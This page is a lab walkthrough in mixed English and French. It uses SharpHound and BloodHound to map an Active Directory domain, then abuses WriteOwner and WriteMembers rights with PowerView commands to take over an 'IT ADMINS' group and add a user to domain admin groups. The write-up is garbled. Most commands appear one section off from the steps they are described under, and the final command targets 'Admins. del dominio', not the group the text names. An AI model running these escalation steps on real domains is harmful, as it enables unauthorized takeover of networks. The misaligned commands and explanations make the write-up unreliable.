---
description: >-
  Active Directory security notes for Analysis with BloodHound, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: shield-halved
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Analysis with BloodHound

After generating the vulnerable objects, you can restart a SharpHound collection:

{% code overflow="wrap" %}
```powershell
 . .\SharpHound.exe
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3252).png" alt=""><figcaption></figcaption></figure>

SharpHound generates a `.zip` file.

Ensuite, on lance BloodHound :

{% code overflow="wrap" %}
```powershell
bloodhound --no-sandbox &
```
{% endcode %}

Then we import the `.zip` file into BloodHound.

After the import, we can see:

* new users;
* new groups;
* les nouvelles ACL ;
* the paths of privilege;
* les relations entre objets.

<figure><img src="../../.gitbook/assets/image (3253).png" alt=""><figcaption></figcaption></figure>

### Finding a path to Domain Admin

<figure><img src="../../.gitbook/assets/image (3254).png" alt=""><figcaption></figcaption></figure>

In BloodHound, we use analysis:

{% code overflow="wrap" %}
```bash
Find Shortest Paths to Domain Admins
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3255).png" alt=""><figcaption></figcaption></figure>

This query finds the shortest paths to the domain administrators group.

In the lab, BloodHound shows for example a group:

```bash
IT ADMINS
```

<figure><img src="../../.gitbook/assets/image (3256).png" alt=""><figcaption></figcaption></figure>

This group contains several users, such as:

```bash
Deidre Corry
Lisette.pru
Gypsy.nelle
```

<figure><img src="../../.gitbook/assets/image (3257).png" alt=""><figcaption></figcaption></figure>

We can then analyze the relationships between groups, for example:

```wasm
Project Management -> IT ADMINS -> Domain Admins
```

The objective is to understand how a misconfiguration of permissions can lead to a privileged group.

<figure><img src="../../.gitbook/assets/image (3259).png" alt=""><figcaption></figcaption></figure>

### Exploitation of poor ACL configuration

> This step is only carried out in an authorized laboratory.

In this scenario, user `monica.cora` has a usable path to the group:

```
IT ADMINS
```

We will use our rights to take control of this group, then progress towards a more privileged group.

<figure><img src="../../.gitbook/assets/image (3267).png" alt=""><figcaption></figcaption></figure>

### Connection with user monica.cora

<figure><img src="../../.gitbook/assets/image (3268).png" alt=""><figcaption></figcaption></figure>

We connect with the user:

{% code overflow="wrap" %}
```
monica.cora
```
{% endcode %}

Password used in the lab:

```
Password123$
```

We open a PowerShell session with this user:

<pre class="language-powershell" data-overflow="wrap"><code class="lang-powershell">runas /user:whoami\monica.cora /netonly powershell

<strong>. C:\Users\user1\Desktop\PowerView.ps1
</strong></code></pre>

Explanation:

* `runas` starts a program with another user;
* `/netonly` uses these credentials only for network access;
* `powershell` ouvre une nouvelle session PowerShell.

### Loading PowerView

In the new PowerShell session:

{% code overflow="wrap" %}
```bash
Set-DomainObjectOwner -Identity "IT ADMINS" -OwnerIdentity monica.cora
```
{% endcode %}

This loads PowerView in `monica.cora`'s session.

<figure><img src="../../.gitbook/assets/image (3269).png" alt=""><figcaption></figcaption></figure>

### Exploitation of the WriteOwner right

The **WriteOwner** right allows you to change the owner of an Active Directory object.

In this scenario, `monica.cora` becomes the owner of the group:

```
IT ADMINS
```

<figure><img src="../../.gitbook/assets/image (3270).png" alt=""><figcaption></figcaption></figure>

Order :

{% code overflow="wrap" %}
```powershell
Add-DomainObjectAcl -TargetIdentity "IT ADMINS" -Rights WriteMembers -PrincipalIdentity monica.cora
```
{% endcode %}

After this step, the owner of the object becomes:

```
WHOAMI\monica.cora
```

<figure><img src="../../.gitbook/assets/image (3271).png" alt=""><figcaption></figcaption></figure>

### Added WriteMembers right

Being the owner of an object generally allows you to modify its DACL.

We therefore add to `monica.cora` the right to modify the members of the `IT ADMINS` group.

{% code overflow="wrap" %}
```powershell
Add-DomainGroupMember -Identity 'IT ADMINS' -Members 'monica.cora'
```
{% endcode %}

This right allows `monica.cora` to add members to the `IT ADMINS` group.

<figure><img src="../../.gitbook/assets/image (3272).png" alt=""><figcaption></figcaption></figure>

### Added monica.cora to the IT ADMINS group

We now add `monica.cora` to the group:

{% code overflow="wrap" %}
```powershell
Add-DomainGroupMember -Identity 'Admins. del dominio' -Members 'monica.cora'
```
{% endcode %}

To check:

```wasm
Get-DomainGroupMember -Identity "IT ADMINS" | select MemberName
```
